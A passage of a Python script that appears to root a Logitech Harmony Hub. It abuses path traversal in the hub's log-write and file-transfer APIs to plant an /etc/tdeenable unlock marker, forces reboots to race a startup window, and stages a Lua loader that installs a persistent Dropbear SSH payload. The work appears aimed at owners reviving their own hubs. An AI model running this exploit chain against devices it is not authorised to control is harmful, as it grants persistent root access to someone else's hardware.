            print(f"{label}: websocket json_put code={code or '?'} preview={response_preview(resp)}")
            if not code or code == "200":
                return True
            if code not in ("202", "203"):
                break
            time.sleep(5)
    return False


def try_websocket_tde_write(host: str, hbus_port: int, domain: str, hub_ids: list[str]) -> bool:
    return websocket_log_put(host, hbus_port, domain, hub_ids, "../etc/tdeenable", "1\n", "write /etc/tdeenable")


def collect_hub_ids(host: str, hbus_port: int, xmpp: XmppTransport, sysinfo_payload: str) -> list[str]:
    hub_ids = extract_numeric_ids(sysinfo_payload)
    for value in discover_hub_ids_http(host, hbus_port):
        if value not in hub_ids:
            hub_ids.append(value)
    hub_id = discover_hub_id(xmpp)
    if hub_id and hub_id not in hub_ids:
        hub_ids.append(hub_id)
    return hub_ids


def save_hub_id_handoff(host: str, hub_id: str, candidates: list[str]) -> list[pathlib.Path]:
    if not hub_id:
        return []

    saved_at = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    metadata = {
        "host": host,
        "hub_id": hub_id,
        "candidates": candidates,
        "saved_at": saved_at,
        "source": "harmony-hub-root",
    }
    written: list[pathlib.Path] = []

    def write_text(path: pathlib.Path, text: str) -> None:
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")
        written.append(path)

    config_dir = pathlib.Path.home() / ".harmony-hub"
    try:
        write_text(config_dir / "hub_id.txt", hub_id + "\n")
        write_text(config_dir / "last_root.json", json.dumps(metadata, indent=2, sort_keys=True) + "\n")

        known_path = config_dir / "known_hubs.json"
        try:
            known = json.loads(known_path.read_text(encoding="utf-8")) if known_path.exists() else {}
            if not isinstance(known, dict):
                known = {}
        except Exception:
            known = {}
        known[host] = metadata
        write_text(known_path, json.dumps(known, indent=2, sort_keys=True) + "\n")
    except OSError as exc:
        print(f"WARNING: could not write per-user Hub ID handoff files: {exc}")

    for name, text in [
        ("harmony_hub_id.txt", hub_id + "\n"),
        ("harmony_hub_id.json", json.dumps(metadata, indent=2, sort_keys=True) + "\n"),
    ]:
        try:
            path = SCRIPT_DIR / name
            path.write_text(text, encoding="utf-8")
            written.append(path)
        except OSError as exc:
            print(f"WARNING: could not write {SCRIPT_DIR / name}: {exc}")

    return written


def refresh_xmpp_session(xmpp: XmppTransport, host: str, xmpp_port: int, label: str) -> None:
    if isinstance(xmpp, JsonRootTransport):
        return
    print(label)
    xmpp.close()
    if not wait_for_port(host, xmpp_port, 60):
        raise SystemExit("XMPP service is not reachable for session refresh")
    xmpp.open()


def _is_connection_or_timeout_error(exc: BaseException) -> bool:
    """Return True when an exception means the hub stopped answering or timed out."""
    if isinstance(exc, (TimeoutError, ConnectionError, OSError, http.client.HTTPException, urllib.error.URLError)):
        return True
    low = str(exc).lower()
    return any(
        needle in low
        for needle in (
            "timed out",
            "timeout",
            "disconnected",
            "connection",
            "broken pipe",
            "reset by peer",
            "before eof",
            "no matching response",
            "eof",
        )
    )


def _quick_hub_ids_http(host: str, port: int, timeout: float = 3.0) -> list[str]:
    """Read Hub ID candidates over 8088 HTTP POST with a short timeout for the boot race."""
    if not host:
        return []
    probes = [
        {"id": 1, "cmd": "setup.account?getProvisionInfo", "timeout": 3000},
        {"id": 2, "cmd": "connect.sysinfo?get", "timeout": 3000},
    ]
    ids: list[str] = []
    for body in probes:
        request = urllib.request.Request(
            f"http://{host}:{port}/",
            data=json.dumps(body, separators=(",", ":")).encode("utf-8"),
            method="POST",
            headers={
                "Origin": "http://sl.dhg.myharmony.com",
                "Content-Type": "application/json",
                "Accept": "application/json",
            },
        )
        try:
            with urllib.request.urlopen(request, timeout=timeout) as response:
                text = response.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            text = exc.read().decode("utf-8", "replace")
        except Exception:
            continue
        for value in extract_numeric_ids(text):
            if value not in ids:
                ids.append(value)
    return ids


def _usb_raw_reboot(usb_args: Any) -> bool:
    """Trigger a hub reboot over raw USB LTCP (0xFF 0x00), bypassing the wedged Lua engine."""
    if usb_args is None:
        return False
    try:
        import harmony_usb_bridge as usb
        with usb.usb_process_lock():
            bridge = usb.HarmonyUsbBridge(usb_args)
            handle, device = bridge.open_handle()
            try:
                usb.raw_reboot_device_on_handle(bridge, handle, device)
                return True
            finally:
                handle.close()
    except Exception as exc:  # noqa: BLE001
        print(f"USB hardware reboot request did not complete: {exc}")
        return False


def _restart_hub_for_wedge_recovery(
    transport: Any,
    host: str,
    hbus_port: int,
    domain: str,
    hub_ids: list[str],
    usb_args: Any = None,
) -> bool:
    """Restart the hub via whichever path reaches it (XMPP, 8088, or USB hbus).

    Never raises if the hub is already wedged and ignores the request; the
    caller still waits for the hub to come back by itself (covering a
    watchdog reset).
    """
    reboot_sent = False
    if isinstance(transport, XmppTransport):
        try:
            resp = transport.call("setup.firmware?reboot", {}, 5)
            print_xmpp("setup.firmware?reboot", resp)
            reboot_sent = resp.code in ("200", "")
        except Exception as exc:  # noqa: BLE001
            print(f"setup.firmware?reboot over XMPP did not complete: {exc}")
        try:
            transport.close()
        except Exception:  # noqa: BLE001
            pass
    elif isinstance(transport, JsonRootTransport):
        is_usb = usb_args is not None or hasattr(transport.transport, "bridge")
        try:
            resp = transport.call("setup.firmware?reboot", {}, 5)
            print_xmpp("setup.firmware?reboot", resp)
            reboot_sent = resp.code in ("200", "")
        except Exception as exc:  # noqa: BLE001
            print(f"setup.firmware?reboot over JSON transport did not complete: {exc}")
        try:
            transport.__exit__(None, None, None)
        except Exception:  # noqa: BLE001
            pass
        if not reboot_sent and is_usb:
            eff_usb = usb_args or getattr(getattr(transport.transport, "bridge", None), "args", None)
            reboot_sent = _usb_raw_reboot(eff_usb)
    elif usb_args is not None:
        try:
            import harmony_usb_bridge as usb
            with JsonRootTransport(usb.UsbHbusTransport(usb_args)) as usb_tr:
                resp = usb_tr.call("setup.firmware?reboot", {}, 5)
                print_xmpp("setup.firmware?reboot", resp)
                reboot_sent = resp.code in ("200", "")
        except Exception as exc:  # noqa: BLE001
            print(f"setup.firmware?reboot over USB hbus did not complete: {exc}")
        if not reboot_sent:
            reboot_sent = _usb_raw_reboot(usb_args)

    if not reboot_sent and host and hub_ids:
        for hub_id in hub_ids:
            try:
                ws_resp = WebSocketTransport(host, hub_id, hbus_port, domain).call("setup.firmware?reboot", {}, 5)
                ws_code = response_code(ws_resp)
                print(f"WebSocket setup.firmware?reboot code={ws_code or '?'}")
                if ws_code in ("200", ""):
                    reboot_sent = True
                    break
            except Exception as exc:  # noqa: BLE001
                print(f"setup.firmware?reboot over WebSocket did not complete: {exc}")

    if not reboot_sent and usb_args is not None and not isinstance(transport, JsonRootTransport):
        reboot_sent = _usb_raw_reboot(usb_args)

    return reboot_sent


def _hub_went_down(host: str, hbus_port: int, limit_seconds: float) -> bool:
    """Wait until the hub actually goes away: 8088 closes or stops answering.

    A port that never closes means the old instance is still up, so racing
    its "startup window" only burns an attempt. A status probe that fails
    counts as the restart having already happened.
    """
    deadline = time.monotonic() + limit_seconds
    last_heartbeat = time.monotonic()
    while time.monotonic() < deadline:
        if not is_port_open(host, hbus_port, timeout=0.4):
            return True
        try:
            JsonRootTransport(HttpPostTransport(host, hbus_port)).call(
                "setup.firmware?status", {}, FW_REBOOT_CALL_TIMEOUT
            )
        except Exception:  # noqa: BLE001 - any failure means the hub is going away
            return True
        if time.monotonic() - last_heartbeat >= 3.0:
            emit_progress(type="progress", step="tde-gate", phase="reboot-wait-down")
            last_heartbeat = time.monotonic()
        time.sleep(0.25)
    return False


def _wait_for_hub_reboot_and_port(
    host: str,
    hbus_port: int,
    reboot_sent: bool,
    usb_args: Any = None,
) -> bool:
    """Wait for the hub to restart (or watchdog-reset) and poll 8088 tightly until it accepts.

    Returns False when the hub never went away: the caller must not race a
    window that belongs to the instance it just asked to reboot.
    """
    if host and hbus_port:
        down_limit = FW_REBOOT_DOWN_WAIT_SECONDS if reboot_sent else FW_REBOOT_WATCHDOG_WAIT_SECONDS
        if not _hub_went_down(host, hbus_port, down_limit):
            print("the hub never went down after the restart request; not racing a startup window.")
            return False

        up_deadline = time.monotonic() + FW_REBOOT_BOOT_WAIT_SECONDS
        up_iters = max(1, int(FW_REBOOT_BOOT_WAIT_SECONDS / FW_REBOOT_POLL_SECONDS) + 1)
        last_heartbeat = time.monotonic()
        for _ in range(up_iters):
            if time.monotonic() >= up_deadline:
                break
            if is_port_open(host, hbus_port, timeout=0.3):
                return True
            if time.monotonic() - last_heartbeat >= 3.0:
                emit_progress(type="progress", step="tde-gate", phase="reboot-wait-up")
                last_heartbeat = time.monotonic()
            time.sleep(FW_REBOOT_POLL_SECONDS)
        return False

    if usb_args is not None:
        import harmony_usb_bridge as usb

        def probe() -> bool:
            try:
                with JsonRootTransport(usb.UsbHbusTransport(usb_args)) as usb_tr:
                    resp = usb_tr.call("setup.firmware?status", {}, FW_REBOOT_CALL_TIMEOUT)
                    return resp.code in ("200", "")
            except Exception:  # noqa: BLE001
                return False

        # Same rule as the LAN path: the hub has to go away before its startup
        # window is worth racing. A USB hub re-enumerates, so the first probe
        # that fails is the down signal.
        down_deadline = time.monotonic() + (
            FW_REBOOT_DOWN_WAIT_SECONDS if reboot_sent else FW_REBOOT_WATCHDOG_WAIT_SECONDS
        )
        saw_down = False
        while time.monotonic() < down_deadline:
            if not probe():
                saw_down = True
                break
            emit_progress(type="progress", step="tde-gate", phase="reboot-wait-down")
            time.sleep(0.5)
        if not saw_down:
            print("the hub never went down after the restart request; not racing a startup window.")
            return False

        up_deadline = time.monotonic() + FW_REBOOT_BOOT_WAIT_SECONDS
        up_iters = max(1, int(FW_REBOOT_BOOT_WAIT_SECONDS / 0.5) + 1)
        for _ in range(up_iters):
            if time.monotonic() >= up_deadline:
                break
            if probe():
                return True
            emit_progress(type="progress", step="tde-gate", phase="reboot-wait-up")
            time.sleep(0.5)
        return False

    return False


def _ws_to_xmpp_response(reply: dict[str, Any]) -> XmppResponse:
    code = response_code(reply)
    data = response_data(reply)
    error = ""
    if isinstance(data, dict):
        code = str(data.get("errorCode", code))
        error = str(data.get("errorString", ""))
    elif isinstance(reply, dict):
        error = str(reply.get("msg", ""))
    payload = data if isinstance(data, str) else json.dumps(data if data is not None else {}, separators=(",", ":"))
    return XmppResponse(json.dumps(reply), code, error, payload)


def _race_boot_window(
    host: str,
    hbus_port: int,
    domain: str,
    hub_ids: list[str],
    usb_args: Any = None,
    transport_kind: str = "xmpp",
) -> str:
    """Fire status, settle and marker back-to-back inside the post-boot window.

    Returns one of:
      "opened"                - /etc/tdeenable verified with "1"
      "written_needs_restart" - marker write accepted (200) but readback still 594
      "real_download"         - status 2 (active firmware download, leave alone)
      "wedged"                - hub stopped answering during the window
      "missed"                - window elapsed without opening the gate
    """
    active_ids = list(hub_ids)
    if host and hbus_port and not active_ids:
        active_ids = _quick_hub_ids_http(host, hbus_port)

    def window_call(cmd: str, params: dict[str, Any]) -> XmppResponse:
        if host and active_ids:
            last_exc: Exception | None = None
            for idx, candidate in enumerate(list(active_ids)):
                try:
                    reply = WebSocketTransport(host, candidate, hbus_port, domain).call(cmd, params, FW_REBOOT_CALL_TIMEOUT)
                    if idx > 0:
                        active_ids.remove(candidate)
                        active_ids.insert(0, candidate)
                    return _ws_to_xmpp_response(reply)
                except Exception as exc:  # noqa: BLE001
                    msg = str(exc)
                    if "Wrong hubId" in msg or "401" in msg:
                        last_exc = exc
                        continue
                    raise
            if last_exc is not None:
                raise last_exc
        if usb_args is not None:
            import harmony_usb_bridge as usb
            with JsonRootTransport(usb.UsbHbusTransport(usb_args)) as usb_tr:
                return usb_tr.call(cmd, params, FW_REBOOT_CALL_TIMEOUT)
        if host:
            return JsonRootTransport(HttpPostTransport(host, hbus_port)).call(cmd, params, FW_REBOOT_CALL_TIMEOUT)
        raise RuntimeError("No transport available for boot window race")

    def window_pair(
        cmd_a: str,
        params_a: dict[str, Any],
        cmd_b: str,
        params_b: dict[str, Any],
    ) -> None:
        """Send two commands so both are in flight on the hub (trigger + settle)."""
        if host and active_ids:
            last_exc: Exception | None = None
            for candidate in list(active_ids):
                try:
                    WebSocketTransport(host, candidate, hbus_port, domain).call_pair(
                        cmd_a, params_a, cmd_b, params_b, FW_REBOOT_CALL_TIMEOUT, FW_REBOOT_CALL_TIMEOUT
                    )
                    return
                except Exception as exc:  # noqa: BLE001
                    msg = str(exc)
                    if "Wrong hubId" in msg or "401" in msg:
                        last_exc = exc
                        continue
                    raise
            if last_exc is not None:
                raise last_exc
        if usb_args is not None:
            import harmony_usb_bridge as usb
            with JsonRootTransport(usb.UsbHbusTransport(usb_args)) as usb_tr:
                usb_tr.call_pair(
                    cmd_a, params_a, cmd_b, params_b, FW_REBOOT_CALL_TIMEOUT, FW_REBOOT_CALL_TIMEOUT
                )
            return
        if host:
            JsonRootTransport(HttpPostTransport(host, hbus_port)).call_pair(
                cmd_a, params_a, cmd_b, params_b, FW_REBOOT_CALL_TIMEOUT, FW_REBOOT_CALL_TIMEOUT
            )
            return
        raise RuntimeError("No transport available for boot window race")

    deadline = time.monotonic() + FW_REBOOT_WINDOW_SECONDS
    max_iters = max(1, int(FW_REBOOT_WINDOW_SECONDS / FW_REBOOT_POLL_SECONDS) + 1)
    for _ in range(max_iters):
        if time.monotonic() >= deadline:
            break
        try:
            st_resp = window_call("setup.firmware?status", {})
            fw_info = parse_fw_status_info(st_resp.payload) if st_resp.code in ("200", "") else None
            status = fw_info["status"] if fw_info else None
            package = (fw_info or {}).get("package") or FW_SETTLE_FALLBACK_PACKAGE
            if status == 2:
                return "real_download"

            if status == 5:
                window_call("setup.firmware?check", fw_check_params(package, 0))
            elif status is not None and not fw_settled(status):
                # Parked at 4 (or anything else the hub can sit at): the settle
                # check only resets when it starts while the status is 5, so
                # both checks go in together and the settle enters behind the
                # trigger instead of after it. Already-settled statuses skip
                # both checks and go straight to the marker write below.
                window_pair(
                    "setup.firmware?check",
                    fw_check_params(package, FW_SETTLE_TRIGGER_RETRY),
                    "setup.firmware?check",
                    fw_check_params(package, 0),
                )
            st_resp = window_call("setup.firmware?status", {})
            fw_info = parse_fw_status_info(st_resp.payload) if st_resp.code in ("200", "") else None
            status = fw_info["status"] if fw_info else status

            if fw_settled(status) or status is None:
                put_resp = window_call(
                    "harmony.log?put",
                    {"resource": [{"fileName": "../etc/tdeenable", "data": "1\n"}]},
                )
                if put_resp.code in ("200", ""):
                    rb_resp = window_call(
                        "connect.jsonfiletransfer?get",
                        {"path": "../../etc", "file": "tdeenable"},
                    )
                    if rb_resp.code == "200" and "1" in rb_resp.payload:
                        return "opened"
                    if tde_marker_is_empty(rb_resp):
                        window_call(
                            "connect.jsonfiletransfer?put",
                            {"path": "../../etc", "file": "tdeenable", "content": "1"},
                        )
                        rb2 = window_call(
                            "connect.jsonfiletransfer?get",
                            {"path": "../../etc", "file": "tdeenable"},
                        )
                        if rb2.code == "200" and "1" in rb2.payload:
                            return "opened"
                    if rb_resp.code == "594":
                        return "written_needs_restart"
                elif put_resp.code != "203":
                    # Non-203 error on log?put; retry briefly inside window.
                    pass
        except Exception as exc:  # noqa: BLE001
            if _is_connection_or_timeout_error(exc):
                return "wedged"
            print(f"Boot-window attempt hit error: {exc}")
        time.sleep(FW_REBOOT_POLL_SECONDS)
    return "missed"


def recover_from_wedged_boot(
    transport: Any,
    host: str,
    xmpp_port: int,
    hbus_port: int,
    domain: str,
    sysinfo_payload: str,
    usb_args: Any = None,
    max_boots: int = FW_REBOOT_RACE_MAX_BOOTS,
) -> str:
    """Restart a discovery-wedged hub and race its post-boot window (up to max_boots)."""
    hub_ids: list[str] = extract_numeric_ids(sysinfo_payload) if sysinfo_payload else []
    if host and not hub_ids:
        hub_ids = _quick_hub_ids_http(host, hbus_port)

    for attempt in range(1, max_boots + 1):
        info(
            "The hub is stuck waiting on Logitech's servers; restarting it to catch "
            f"its startup window (attempt {attempt}/{max_boots})..."
        )
        emit_progress(
            type="progress",
            step="tde-gate",
            phase="reboot-race",
            attempt=attempt,
            maxAttempts=max_boots,
        )
        reboot_sent = _restart_hub_for_wedge_recovery(
            transport if attempt == 1 else None,
            host,
            hbus_port,
            domain,
            hub_ids,
            usb_args=usb_args,
        )
        print("Waiting for the hub to finish restarting...")
        if not _wait_for_hub_reboot_and_port(host, hbus_port, reboot_sent, usb_args=usb_args):
            print(f"Hub did not answer in time after restart attempt {attempt}/{max_boots}.")
            continue

        print("Hub is back; checking update status, settling, and writing the unlock marker...")
        outcome = _race_boot_window(
            host,
            hbus_port,
            domain,
            hub_ids,
            usb_args=usb_args,
        )
        if outcome == "real_download":
            raise SystemExit(FW_DOWNLOAD_203_GUIDANCE)
        if outcome in ("opened", "written_needs_restart"):
            info(f"Caught the startup window on boot {attempt}/{max_boots}: status settled and unlock marker written.")
            if isinstance(transport, XmppTransport):
                if wait_for_port(host, xmpp_port, 30):
                    transport.open()
            elif isinstance(transport, JsonRootTransport):
                # The pre-reboot session handle is stale (the gadget
                # re-enumerated); begin_session() alone would keep it, and
                # its first write is the 1167/995 staging failure. Force a
                # fresh handle on the re-enumerated device.
                transport.__exit__(None, None, None)
                transport.__enter__()
            return outcome
        print(f"Attempt {attempt}/{max_boots} missed the startup window before Logitech's servers hung.")

    raise SystemExit(FW_WEDGE_FAILED_MESSAGE)


def open_tde_gate(
    xmpp: XmppTransport,
    host: str,
    xmpp_port: int,
    hbus_port: int,
    domain: str,
    sysinfo_payload: str,
    usb_args: Any = None,
) -> None:
    step("Opening TDE Gate")
    info("Writing /etc/tdeenable through the selected local log-write transport.")
    info("That marker unlocks the hub's development file-transfer API for the rest of the install.")
    print("Checking whether /etc/tdeenable is already present...")
    stopped_answering = False
    needs_reboot_race = False
    saw_fw_download_203 = False
    ok = False
    resp = XmppResponse("", "", "", "")

    try:
        ok, resp = tde_readback(xmpp, "verify /etc/tdeenable (pre-check)")
    except Exception as exc:  # noqa: BLE001
        if not _is_connection_or_timeout_error(exc):
            raise
        print(f"pre-check readback stopped answering: {exc}")
        stopped_answering = True

    if not stopped_answering:
        if ok:
            info("TDE gate is already open; skipping the log-write marker.")
            return
        if tde_marker_is_empty(resp) and fill_empty_tde_marker(xmpp):
            info("TDE gate is open (empty marker filled).")
            return
        print("Opening TDE gate with harmony.log?put traversal...")
        try:
            saw_fw_download_203 = log_put_tde_marker(xmpp)
            time.sleep(1)
            ok, resp = tde_readback(xmpp, "verify /etc/tdeenable")
        except Exception as exc:  # noqa: BLE001
            if not _is_connection_or_timeout_error(exc):
                raise
            print(f"marker write stopped answering: {exc}")
            stopped_answering = True

    if not stopped_answering:
        if ok:
            info("TDE gate is open.")
            return
        if tde_marker_is_empty(resp) and fill_empty_tde_marker(xmpp):
            info("TDE gate is open (empty marker filled).")
            return

    if not stopped_answering and saw_fw_download_203:
        # A 203 that outlived the boot window means the hub's own update check
        # never settled: it talks to Logitech's dead cloud, and while that
        # check is wedged or still in flight the status sits at 5 (or at the
        # 4 it boots with). Settle it locally, then write the marker again.
        step("Settling the software-update status that answers 203")
        settled = False
        try:
            settled = settle_fw_download_status(xmpp, host, xmpp_port)
        except Exception as exc:  # noqa: BLE001
            if not _is_connection_or_timeout_error(exc):
                raise
            print(f"software-update settle stopped answering: {exc}")
            stopped_answering = True

        if not stopped_answering and settled:
            try:
                still_203 = log_put_tde_marker(xmpp, attempts=FW_DOWNLOAD_RETRY_ATTEMPTS)
                time.sleep(1)
                ok, resp = tde_readback(xmpp, "verify /etc/tdeenable after settling the software-update status")
            except Exception as exc:  # noqa: BLE001
                if not _is_connection_or_timeout_error(exc):
                    raise
                print(f"marker write after settle stopped answering: {exc}")
                stopped_answering = True
            else:
                if ok:
                    info("TDE gate is open.")
                    return
                if tde_marker_is_empty(resp) and fill_empty_tde_marker(xmpp):
                    info("TDE gate is open (empty marker filled).")
                    return
                if still_203 or resp.code == "203":
                    needs_reboot_race = True
                else:
                    print(
                        "the software-update status settled but the marker write is still not "
                        "landing; continuing with the remaining fallbacks below."
                    )
        elif not stopped_answering:
            fw_info = None
            try:
                fw_info = read_fw_status_info(xmpp)
            except Exception as exc:  # noqa: BLE001
                if _is_connection_or_timeout_error(exc):
                    stopped_answering = True
            if not stopped_answering:
                if fw_info and fw_info.get("status") == 2:
                    # Real firmware download in progress: leave it alone and
                    # fall through to the 203 download guidance.
                    pass
                else:
                    needs_reboot_race = True

    if stopped_answering or needs_reboot_race:
        step("Restarting Hub To Catch Startup Window")
        outcome = recover_from_wedged_boot(
            xmpp,
            host,
            xmpp_port,
            hbus_port,
            domain,
            sysinfo_payload,
            usb_args=usb_args,
        )
        if outcome == "opened":
            info("TDE gate is open.")
            return
        if outcome == "written_needs_restart":
            if isinstance(xmpp, JsonRootTransport):
                ok, resp = tde_readback(xmpp, "verify /etc/tdeenable after boot window")
                if ok:
                    info("TDE gate is open.")
                    return
            else:
                reopen_xmpp_after_app_restart(
                    xmpp,
                    host,
                    xmpp_port,
                    "TDE marker write was accepted during the startup window, but this app instance still reports production mode",
                )
                ok, resp = tde_readback(xmpp, "verify /etc/tdeenable after app restart")
                if ok:
                    info("TDE gate opened after app-layer restart.")
                    return

    if isinstance(xmpp, JsonRootTransport):
        if resp.code == "598":
            raise SystemExit(
                "TDE gate is open but /etc/tdeenable is still empty (598 Empty file) after writing "
                "content '1' through connect.jsonfiletransfer?put on the selected JSON transport. "
                "Capture the full output and report it; do not reboot expecting the content to appear."
            )
        detail = f" {FW_DOWNLOAD_203_GUIDANCE}" if saw_fw_download_203 else ""
        raise SystemExit(f"TDE gate failed on selected JSON transport: code={resp.code} error={resp.error}; no fallback/reboot attempted.{detail}")

    if resp.code == "594":
        info("The marker write was accepted, but this app process still says production mode; requesting an app-layer restart.")
        reopen_xmpp_after_app_restart(
            xmpp,
            host,
            xmpp_port,
            "TDE marker write was accepted, but this app instance still reports production mode",
        )
        ok, resp = tde_readback(xmpp, "verify /etc/tdeenable after app restart")
        if ok:
            info("TDE gate opened after app-layer restart.")
            return

    hub_ids = [] if isinstance(xmpp, JsonRootTransport) else collect_hub_ids(host, hbus_port, xmpp, sysinfo_payload)

    if resp.code == "594" and hub_ids and try_websocket_tde_write(host, hbus_port, domain, hub_ids):
        info("Retrying the marker write through WebSocket because this firmware parses that path more reliably.")
        time.sleep(1)
        ok, resp = tde_readback(xmpp, "verify /etc/tdeenable after WebSocket write")
        if ok:
            info("TDE gate opened after WebSocket marker write.")
            return
        if resp.code == "594":
            reopen_xmpp_after_app_restart(
                xmpp,
                host,
                xmpp_port,
                "WebSocket marker write was accepted, but TDE gate is still closed",
            )
            ok, resp = tde_readback(xmpp, "verify /etc/tdeenable after WebSocket app restart")
            if ok:
                info("TDE gate opened after WebSocket marker write and app-layer restart.")
                return

    if resp.code == "598":
        raise SystemExit(
            "TDE gate is open but /etc/tdeenable is still empty (598 Empty file) after writing "
            "content '1' through connect.jsonfiletransfer?put. Hal's /tde/enable write creates the "
            "marker empty and the readback above is the proof of which state the hub is in; capture "
            "the full output and report it instead of rebooting."
        )
    if resp.code == "594":
        detail = f" {FW_DOWNLOAD_203_GUIDANCE}" if saw_fw_download_203 else ""
        raise SystemExit(
            "TDE gate stayed closed after marker write attempts. "
            "That means the hub accepted harmony.log?put, but /etc/tdeenable was not visible to system.tdeEnable(). "
            "Run this again; if it repeats, capture the full output because the write primitive is landing somewhere else."
            f"{detail}"
        )
    if resp.code != "200":
        raise SystemExit(f"verify /etc/tdeenable failed: code={resp.code or '?'} error={resp.error or '-'}")
    raise SystemExit("TDE readback did not contain expected marker")


def upload_and_install(
    xmpp: XmppTransport,
    host: str,
    xmpp_port: int,
    hbus_port: int,
    domain: str,
    package_name: str,
    stage_path: str,
    manifest: dict[str, Any],
    chunks: dict[str, str],
    sysinfo_payload: str,
    usb_args: Any = None,
) -> tuple[str, list[str]]:
    package_abs = f"/pkg/{package_name}"
    stage_chunks_abs = stage_path + "/chunks"

    open_tde_gate(xmpp, host, xmpp_port, hbus_port, domain, sysinfo_payload, usb_args=usb_args)
    step("Selecting Installer Transport")
    info("POST/USB stay on the selected transport; the legacy XMPP path may use WebSocket writes.")
    hub_ids = [] if isinstance(xmpp, JsonRootTransport) else collect_hub_ids(host, hbus_port, xmpp, sysinfo_payload)
    selected_hub_id = hub_ids[0] if hub_ids else ""
    if hub_ids:
        print("auto_detected_hub_ids=" + ",".join(hub_ids))
    else:
        info("No WebSocket hub ID selected; using the selected root transport throughout.")

    def raw_log_put(file_name: str, data: str, label: str, timeout: int = 30, quiet: bool = False) -> None:
        if hub_ids and websocket_log_put(host, hbus_port, domain, hub_ids, file_name, data, label, timeout, quiet):
            return
        try:
            log_put(xmpp, file_name, data, label, timeout)
            return
        except SystemExit as exc:
            if "code=203" in str(exc):
                # The stock software-update gate is parked (status 4/5). The
                # WebSocket attempt above already tried to settle; try once
                # more over the selected transport before giving up, so the
                # lan-root-xmpp path no longer dies at the first write.
                print(f"{label}: hub answered 203; settling its software-update status and retrying...")
                try:
                    settled = settle_fw_download_status(xmpp, host, xmpp_port)
                except Exception as settle_exc:  # noqa: BLE001
                    print(f"{label}: software-update settle did not complete: {settle_exc}")
                    settled = False
                if settled:
                    log_put(xmpp, file_name, data, label, timeout)
                    return
            if not isinstance(xmpp, JsonRootTransport):
                raise
            # harmony.log?put is mode-3-only. On an unprovisioned hub the
            # unlocked JSON file API is the only writer, and it only accepts
            # JSON text; Lua source cannot go through it.
            print(f"log writer unavailable ({exc}); falling back to jsonfiletransfer?put")
        json_put_traversal(xmpp, file_name, data, label)

    def structured_put(path: str, file_name: str, content: Any, label: str, timeout: int = 30) -> None:
        if hub_ids and websocket_json_put(host, hbus_port, domain, hub_ids, path, file_name, content, label, timeout):
            return
        json_put(xmpp, path, file_name, content, label)

    # USB only: the link needs a short settle after the race reboot, and the
    # first staging writes get the LAN path's settle-and-retry treatment —
    # bounded retries on the transient post-reboot HID errors (1167/995 and
    # equivalents), re-opening the HID device between tries. LAN (XMPP /
    # WebSocket) writes are fresh connections and keep their existing 203
    # settle-and-retry in raw_log_put above, unchanged.
    is_usb_staging = _is_usb_root_transport(xmpp)

    def staging_write(write: Any, label: str) -> None:
        if not is_usb_staging:
            write()
            return
        last_exc: BaseException | None = None
        for attempt in range(1, USB_STAGING_RETRY_ATTEMPTS + 1):
            try:
                write()
                return
            except BaseException as exc:  # noqa: BLE001 - re-raised unless transient USB
                if isinstance(exc, (KeyboardInterrupt, SystemExit)) or not _is_transient_usb_error(exc):
                    raise
                last_exc = exc
                if attempt >= USB_STAGING_RETRY_ATTEMPTS:
                    break
                delay = USB_STAGING_RETRY_DELAYS[min(attempt - 1, len(USB_STAGING_RETRY_DELAYS) - 1)]
                print(
                    f"{label}: USB link not settled yet ({exc}); waiting {delay:g}s, "
                    f"re-opening the HID device and retrying "
                    f"(attempt {attempt + 1}/{USB_STAGING_RETRY_ATTEMPTS})..."
                )
                time.sleep(delay)
                try:
                    _reopen_usb_transport(xmpp)
                except Exception as reopen_exc:  # noqa: BLE001 - the retry below reports it
                    print(f"{label}: re-opening the HID device did not complete: {reopen_exc}")
        raise SystemExit(USB_STAGING_FAILED_MESSAGE) from last_exc

    step("Staging Installer Package")
    info(f"Temporary package: {package_name}")
    info(f"Temporary stage path: {stage_path}")
    info("Writing a tiny Lua loader plus split installer chunks so the hub's log writer does not create empty files.")
    print(f"Uploading Lua installer package {package_name}...")
    if is_usb_staging:
        info(
            f"Letting the USB link settle for {USB_STAGING_SETTLE_SECONDS:g}s after the hub restart "
            "before the first staging write..."
        )
        time.sleep(USB_STAGING_SETTLE_SECONDS)
    staging_write(lambda: structured_put(data_traversal_path(package_abs), "manifest.json", {"plugin": package_name}, "write package manifest"), "write package manifest")
    staging_write(lambda: structured_put(data_traversal_path(stage_chunks_abs), ".mkdir.json", {"ok": True}, "create stage chunks dir"), "create stage chunks dir")
    staging_write(lambda: raw_log_put(cache_traversal_path(package_abs + "/" + package_name + ".lua"), build_loader_lua(stage_path), "write package loader lua"), "write package loader lua")
    stager_parts = split_text(build_stager_lua(stage_path), LUA_CHUNK_SIZE)
    info(f"Hub-side installer Lua split into {len(stager_parts)} parts of at most {LUA_CHUNK_SIZE} bytes.")
    staging_write(lambda: raw_log_put(cache_traversal_path(stage_path + "/loader.count"), str(len(stager_parts)) + "\n", "write loader count"), "write loader count")
    for index, part in enumerate(stager_parts, 1):
        staging_write(lambda part=part, index=index: raw_log_put(cache_traversal_path(stage_path + f"/loader.{index}"), part, f"loader part {index}/{len(stager_parts)}"), f"loader part {index}/{len(stager_parts)}")
    staging_write(
        lambda: structured_put(
            data_traversal_path(stage_path),
            "manifest.json",
            json.dumps(manifest, separators=(",", ":")) + "\n",
            "write stage manifest",
        ),
        "write stage manifest",
    )

    step("Verifying Staged Files")
    info("Checking staged files before uploading the payload.")
    refresh_xmpp_session(xmpp, host, xmpp_port, "Refreshing XMPP session before readback checks...")
    pkg = json_get(xmpp, data_traversal_path(package_abs), "manifest.json", "read package manifest")
    plugin = json_get(xmpp, data_traversal_path(package_abs), package_name + ".lua", "read package lua")
    stage = json_get(xmpp, data_traversal_path(stage_path), "manifest.json", "read stage manifest")
    if package_name not in pkg.payload or stage_path not in plugin.payload or "rootssh-lan-xmpp" not in stage.payload:
        raise SystemExit("readback mismatch; refusing to trigger installer")

    step("Uploading Persistent SSH Payload")
    info("This is the slow part. Chunks are deliberately small to avoid the firmware's silent log-write truncation.")
    total_chunks = len(chunks)
    print(f"Uploading {total_chunks} Dropbear payload chunks...")
    emit_progress(type="progress", step="usb-root", phase="upload-chunks", index=0, total=total_chunks)
    last_xmpp_refresh = time.monotonic()
    for index, name in enumerate(sorted(chunks), 1):
        if not isinstance(xmpp, JsonRootTransport) and (
            index % 25 == 0 or time.monotonic() - last_xmpp_refresh >= 30
        ):
